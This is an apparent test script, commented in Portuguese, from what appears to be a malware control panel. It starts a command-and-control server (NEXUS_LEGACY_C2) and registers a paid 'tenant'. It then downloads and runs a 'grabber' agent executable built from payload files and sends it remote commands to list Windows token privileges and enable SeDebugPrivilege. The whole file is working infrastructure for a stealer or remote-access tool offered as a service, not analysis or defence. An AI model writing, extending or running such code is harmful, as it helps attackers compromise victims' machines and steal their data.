// language: JavaScript (ESM), file: painel/tools/test-privilegios.mjs
// priv_list / priv_enable: o agente enumera e habilita privilégios do token.

import { spawn } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(HERE, '..');
const PORTA = 8898 + Math.floor(Math.random() * 6);
const TOKEN = 'pv' + Math.floor(Math.random() * 1e6);
const BASE = `http://127.0.0.1:${PORTA}`;
const DIR = fs.mkdtempSync(path.join(os.tmpdir(), '2p-pv-'));
const esperar = (ms) => new Promise((r) => setTimeout(r, ms));

let ok = 0;
let falhou = 0;
function check(nome, cond, detalhe = '') {
  if (cond) { ok += 1; console.log(`  ok   ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
  else { falhou += 1; console.log(`  FAIL ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
}

async function json(caminho, opcoes = {}) {
  const r = await fetch(BASE + caminho, opcoes);
  const t = await r.text();
  try { return { status: r.status, corpo: JSON.parse(t) }; } catch { return { status: r.status, corpo: t }; }
}

async function main() {
  for (const nome of ['base.exe', 'payload_key.h', 'payload.bin']) {
    const origem = path.join(ROOT, 'data', nome);
    if (fs.existsSync(origem)) fs.copyFileSync(origem, path.join(DIR, nome));
  }
  const painel = spawn(process.execPath, [path.join(ROOT, 'server.mjs')], {
    cwd: ROOT,
    env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', NEXUS_PORT: String(PORTA), NEXUS_DATA: DIR, NEXUS_TOKEN: TOKEN, NEXUS_PUBLIC_URL: BASE, NEXUS_SOCKS: '0' },
    stdio: 'ignore',
  });
  try {
    for (let i = 0; i < 60; i += 1) { await esperar(250); try { await fetch(BASE + '/api/status'); break; } catch { /* sobe */ } }
    const criado = await json('/api/admin/tenant?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ action: 'create', name: 'Priv', days: 30 }),
    });
    const exe = path.join(DIR, 'alvo.exe');
    const dl = await fetch(BASE + '/x?token=' + criado.corpo.token);
    fs.writeFileSync(exe, Buffer.from(await dl.arrayBuffer()));
    const alvo = spawn(exe, [], {
      env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', GRABBER_CHILD_MODE: 'agent', GRABBER_AGENT_NO_INSTALL: '1' },
      stdio: 'ignore', windowsHide: true,
    });
    let id = null;
    for (let i = 0; i < 60; i += 1) {
      await esperar(500);
      const lista = await json('/api/clients?token=' + TOKEN);
      if (lista.corpo && lista.corpo.clients && lista.corpo.clients.length) { id = lista.corpo.clients[0].id; break; }
    }
    check('agente registrou', Boolean(id));
    if (!id) return;

    async function comando(tipo, payload = {}) {
      const p = await json('/api/client/command?token=' + TOKEN, {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ client: id, type: tipo, payload }),
      });
      const rid = p.corpo && p.corpo.request_id;
      for (let i = 0; i < 60 && rid; i += 1) {
        await esperar(500);
        const r = await json(`/api/client/result?id=${rid}&token=${TOKEN}`);
        if (r.corpo && r.corpo.pending === false) return r.corpo;
      }
      return null;
    }

    const lista = await comando('priv_list');
    const itens = (lista && lista.privileges) || [];
    check('priv_list respondeu', Boolean(lista && lista.ok && itens.length >= 6), itens.length + ' privilégio(s)');
    const imp = itens.find((p) => p.name === 'SeImpersonatePrivilege');
    check('SeImpersonate presente', Boolean(imp && imp.held === true), imp ? JSON.stringify(imp) : 'ausente');

    const habilitou = await comando('priv_enable', { name: 'SeDebugPrivilege' });
    const debug = ((habilitou && habilitou.privileges) || []).find((p) => p.name === 'SeDebugPrivilege');
    check('SeDebug habilitado', Boolean(debug && debug.enabled === true), debug ? JSON.stringify(debug) : 'sem resposta');
    try { alvo.kill(); } catch { /* saiu */ }
  } finally {
    try { painel.kill(); } catch { /* morreu */ }
  }
}

try { await main(); } finally {
  try { fs.rmSync(DIR, { recursive: true, force: true }); } catch { /* preso */ }
}
console.log(`\n${ok} ok, ${falhou} falha(s)`);
process.exit(falhou ? 1 : 0);
